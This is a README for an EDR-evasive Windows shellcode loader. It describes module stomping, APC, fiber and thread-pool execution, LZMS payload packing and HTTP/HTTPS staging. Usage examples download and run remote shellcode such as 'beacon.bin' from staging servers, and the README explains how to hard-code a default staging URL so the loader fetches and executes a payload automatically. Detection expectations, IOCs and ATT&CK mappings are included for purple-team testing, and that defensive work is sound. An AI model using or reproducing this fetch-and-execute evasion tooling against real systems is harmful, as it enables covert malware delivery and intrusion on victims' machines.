# OPSEC-Focused Shellcode Loader

Production-grade proof-of-concept shellcode loader with multiple execution methods optimized for EDR evasion.

## ⚠️ LEGAL NOTICE

**AUTHORIZED USE ONLY**

This tool is for:
- Authorized penetration testing with written permission
- Purple team exercises
- Security research in isolated environments
- Educational purposes

Unauthorized use is illegal and unethical.

## Features

### Execution Methods

1. **Thread Pool** (Recommended)
   - Leverages Windows thread pool infrastructure
   - No CreateThread IOCs
   - Medium-high evasion

2. **APC Queue**
   - Uses Windows APC mechanism
   - No new thread creation
   - Medium evasion

3. **Fiber-Based**
   - User-mode scheduling
   - Rarely monitored by EDR
   - High evasion

4. **Module Stomping** (Highest Evasion)
   - Executes from legitimate DLL memory
   - Call stacks point to real modules
   - Very high evasion

5. **Direct** (Debug Only)
   - Simple direct execution
   - Low OPSEC, for testing only

### OPSEC Features

- ✅ Never uses RWX memory pages
- ✅ Always RW → RX transitions
- ✅ Memory-mapped file I/O
- ✅ HTTP/HTTPS payload staging
- ✅ LZMS payload decompression
- ✅ Entropy analysis
- ✅ Secure memory cleanup
- ✅ Verbose logging option
- ✅ Multiple execution methods

## Building

### Windows (Visual Studio)
```cmd
REM Open "x64 Native Tools Command Prompt"
build.bat
```

### Windows (MinGW)
```bash
make
```

## Usage
```cmd
loader.exe [options] <payload.bin|URL>

Options:
  -m <method>    Execution method (1-3, default: 1)
  -u <url>       Download payload from URL (HTTP/HTTPS staging)
  -v             Verbose output
  -p             Pause before execution
  -n             No cleanup on exit
  -h             Show help
```

### Examples

**File-based loading:**
```cmd
REM Basic usage (APC method)
loader.exe payload.bin

REM Module stomping with verbose output
loader.exe -m 3 -v payload.bin

REM Fiber method with pause
loader.exe -m 2 -p calc.bin
```

**HTTP/HTTPS staging:**
```cmd
REM Download and execute from HTTP
loader.exe -u http://192.168.1.100/payload.bin

REM Download from HTTPS with verbose output
loader.exe -u https://example.com/calc.bin -v

REM Full example: HTTPS staging + Module Stomping
loader.exe -u https://10.0.0.50/beacon.bin -m 3 -v -p
```

## Creating Test Payloads

### Safe MessageBox (msfvenom)
```bash
msfvenom -p windows/x64/messagebox \
    TEXT="Test" TITLE="PoC" \
    -f raw -o payload.bin
```

### Calc.exe Launcher
```bash
msfvenom -p windows/x64/exec \
    CMD=calc.exe \
    -f raw -o calc.bin
```

### Simple NOP Test
```python
# test_payload.py
with open('test.bin', 'wb') as f:
    f.write(b'\x90' * 100)  # NOP sled
    f.write(b'\xC3')        # RET
```

## LZMS Payload Compression

### Overview

The loader now supports **LZMS-compressed payloads** for purple team detection testing. LZMS (Lempel-Ziv-Markov chain-Algorithm) is a Microsoft compression algorithm that provides excellent compression ratios and is less commonly detected than traditional compression formats.

### Why LZMS?

- **Detection evasion testing**: Test if EDR can detect decompression routines
- **Signature bypass**: Compressed payloads have different signatures than raw shellcode
- **Real-world simulation**: Many malware families use compression
- **Purple team scenarios**: Validate detection of decompression operations

### Compressing Payloads

Use the included `lzms_compress.py` script:

```bash
# Basic usage
python lzms_compress.py payload.bin payload.lzms

# Example: Compress calc shellcode
python lzms_compress.py calc.bin calc_compressed.lzms
```

The script will:
1. Read the input payload
2. Compress using Windows LZMS API
3. Add custom header with magic bytes and original size
4. Write compressed output

### File Format

The compressed file format:
```
[0-3]:  Magic bytes "LZMS" (0x4C5A4D53)
[4-7]:  Original size (little-endian DWORD)
[8+]:   Compressed data
```

### Loading Compressed Payloads

The loader **automatically detects** LZMS compression:

```cmd
REM Basic usage - automatically decompresses
loader.exe payload.lzms

REM With execution method
loader.exe -m 3 -v payload.lzms

REM HTTP staging with compressed payload
loader.exe -u http://192.168.1.100/payload.lzms -v
```

The loader will:
1. Load the file
2. Detect LZMS magic bytes
3. Decompress to original shellcode
4. Execute using selected method

### Detection Testing Scenarios

**Test 1: Decompression Detection**
```cmd
REM Test if EDR detects decompression API usage
loader.exe -v payload.lzms
```

**Expected detections:**
- `CreateDecompressor` / `Decompress` API calls
- Suspicious use of compression APIs
- High-entropy data being decompressed

**Test 2: Combined Compression + Evasive Execution**
```cmd
REM Test full evasion chain
loader.exe -m 3 -v payload.lzms
```

**Expected detections:**
- Decompression routine execution
- Module stomping behavior
- Compressed payload on disk

**Test 3: Staged Compressed Payload**
```cmd
REM Test download + decompress + execute
loader.exe -u http://192.168.1.100/payload.lzms -m 2 -v
```

**Expected detections:**
- Network staging
- LZMS decompression
- Fiber-based execution

### Compression Ratio Example

Typical compression results:
```
Original size:    4096 bytes
Compressed size:  2341 bytes
Savings:          1755 bytes (42.84%)
```

### Purple Team Workflow

1. **Create baseline payload** using msfvenom
2. **Compress with LZMS** using lzms_compress.py
3. **Deploy in test environment**
4. **Execute with loader**
5. **Monitor EDR alerts** for:
   - Compression API usage
   - Entropy changes
   - Memory decompression
6. **Tune detection rules** accordingly
7. **Document IOCs**

### MITRE ATT&CK Mapping

- **T1027.002**: Obfuscated Files or Information: Software Packing
- **T1140**: Deobfuscate/Decode Files or Information
- **T1027**: Obfuscated Files or Information

### Requirements

- **Loader**: Windows 8+ (for LZMS decompression API)
- **Compression script**: Windows with Python 3.x
- **Library**: Cabinet.dll (included in Windows)

## HTTP/HTTPS Payload Staging

### Overview

The loader supports downloading payloads from remote servers via HTTP/HTTPS. This feature is designed for **purple team testing** to validate EDR detection of payload staging behaviors.

### Setting Up a Test Server

**Python HTTP server (simple testing):**
```bash
# In directory with payload files
python3 -m http.server 8080

# Access from loader
loader.exe -u http://192.168.1.100:8080/payload.bin
```

**Python HTTPS server (realistic testing):**
```bash
# Generate self-signed cert
openssl req -new -x509 -keyout server.pem -out server.pem -days 365 -nodes

# Create HTTPS server
python3 << 'EOF'
import http.server, ssl
server_address = ('0.0.0.0', 8443)
httpd = http.server.HTTPServer(server_address, http.server.SimpleHTTPRequestHandler)
httpd.socket = ssl.wrap_socket(httpd.socket, server_side=True, certfile='server.pem')
httpd.serve_forever()
EOF

# Access from loader
loader.exe -u https://192.168.1.100:8443/payload.bin
```

### Default Staging URL

You can set a default staging URL in `include/loader.h`:

```c
// Change this line:
#define DEFAULT_STAGING_URL NULL

// To your default server:
#define DEFAULT_STAGING_URL "http://192.168.1.100:8080/payload.bin"
```

When a default URL is set, running `loader.exe` with no arguments will automatically download from the default URL.

### Detection Testing Scenarios

**Test 1: HTTP Staging Detection**
```cmd
REM Test if EDR detects HTTP download of suspicious payload
loader.exe -u http://192.168.1.100/payload.bin -v
```

**Expected detections:**
- Network connection to non-standard server
- Download of high-entropy data
- Execution from downloaded content

**Test 2: HTTPS Staging Detection**
```cmd
REM Test if EDR can inspect HTTPS traffic
loader.exe -u https://192.168.1.100:8443/payload.bin -v
```

**Expected detections:**
- SSL/TLS connection to untrusted certificate
- HTTPS traffic to suspicious endpoint
- Post-download memory analysis

**Test 3: Combined Staging + Evasive Execution**
```cmd
REM Test full attack chain
loader.exe -u https://10.0.0.50/beacon.bin -m 3 -v
```

**Expected detections:**
- Network staging behavior
- Module stomping execution
- Call stack anomalies

### Purple Team Workflow

1. **Set up controlled staging server** in lab environment
2. **Configure EDR/NDR monitoring** on test endpoint
3. **Execute staged payload** with different methods
4. **Analyze detection logs**:
   - Was the download detected?
   - Was execution blocked?
   - What were the IOCs?
5. **Tune detection rules** based on results
6. **Document TTPs** for defensive playbooks

### Network IOCs to Monitor

- **DNS queries** to staging server
- **HTTP/HTTPS connections** to non-standard ports
- **User-Agent strings** (currently "Mozilla/5.0")
- **Downloaded file entropy** (high for packed/encrypted payloads)
- **Memory allocation** after network activity
- **RW → RX transitions** post-download

### MITRE ATT&CK Mapping

- **T1105**: Ingress Tool Transfer
- **T1071.001**: Application Layer Protocol: Web Protocols
- **T1573**: Encrypted Channel
- **T1027**: Obfuscated Files or Information
- **T1055**: Process Injection (post-staging)

## Testing Methodology

1. **Isolated Environment**
   - Air-gapped VM
   - Snapshot before testing
   - No production data

2. **Baseline Testing**
   - Disable AV/EDR
   - Verify functionality
   - Enable procmon

3. **Detection Validation**
   - Enable EDR
   - Test all methods
   - Document IOCs

4. **Cleanup**
   - Revert snapshot
   - Analyze logs
   - Update defenses

## Detection Signatures

### Expected EDR Alerts

- Suspicious memory allocation
- VirtualProtect to executable
- Execution from non-module memory
- Thread pool from heap memory
- Module integrity violation (stomping)

### Sysmon Events

- Event ID 10: Process access
- Event ID 8: CreateRemoteThread (for some methods)
- Event ID 7: Image load
- Event ID 11: File create

## Project Structure
```
shellcode_loader/
├── include/          # Header files
│   ├── loader.h
│   ├── file_ops.h
│   ├── execution.h
│   └── utils.h
├── src/              # Source files
│   ├── main.c
│   ├── file_operations.c
│   ├── execution_methods.c
│   └── utils.c
├── build/            # Build output
├── build.bat         # MSVC build script
├── Makefile          # MinGW makefile
└── README.md
```

## License

Educational use only. No warranty provided.

## Disclaimer

The authors are not responsible for misuse of this tool. Use responsibly and legally.